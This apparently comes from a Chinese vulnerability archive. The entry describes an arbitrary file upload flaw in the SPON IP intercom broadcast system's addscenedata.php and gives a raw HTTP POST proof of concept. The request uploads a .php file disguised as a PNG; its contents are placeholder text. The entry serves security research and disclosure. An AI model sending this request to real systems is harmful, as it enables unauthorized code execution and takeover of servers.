---
title: SPON IP网络对讲广播系统 addscenedata.php 任意文件上传漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: SPON IP网络对讲广播系统
published: '2021-08-30'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-2738.html
biupoc_url: https://poc.biu.life/ti/70Q1a7MURncByQAJPhV4ABqc9m5Ws6_6iZaA5NqKnggDeULv7J-cftAFaj-3Rx90NDQlkGdQ571C7YcEaelVVhkl2rE_qN9xqZMEaCZsyoGdMnp12M4_1TjU8O3VbMSm3wOrCA
references:
- https://www.ddpoc.com/DVB-2021-2738.html
---

# SPON IP网络对讲广播系统 addscenedata.php 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/70Q1a7MURncByQAJPhV4ABqc9m5Ws6_6iZaA5NqKnggDeULv7J-cftAFaj-3Rx90NDQlkGdQ571C7YcEaelVVhkl2rE_qN9xqZMEaCZsyoGdMnp12M4_1TjU8O3VbMSm3wOrCA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：SPON IP网络对讲广播系统
- **收录日期**：2021-08-30
- **PoC 状态**：Public

## 描述

世邦通信股份有限公司I SPON IP网络对讲广播系统 addscenedata.php 存在文件上传漏洞，攻击者可利用该漏洞获取服务器控制权限。

## PoC

```http
POST /php/addscenedata.php HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 197
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW

------WebKitFormBoundary7MA4YWxkTrZu0gW
Content-Disposition: form-data; name="upload"; filename="666666.php"
Content-Type: image/png

6666666666666666
------WebKitFormBoundary7MA4YWxkTrZu0gW--
```

独立文件：[`pocs/2021/2021_spon-ip网络对讲广播系统-addscenedata-php-任意文件上传漏洞.http`](../../pocs/2021/2021_spon-ip网络对讲广播系统-addscenedata-php-任意文件上传漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-2738.html
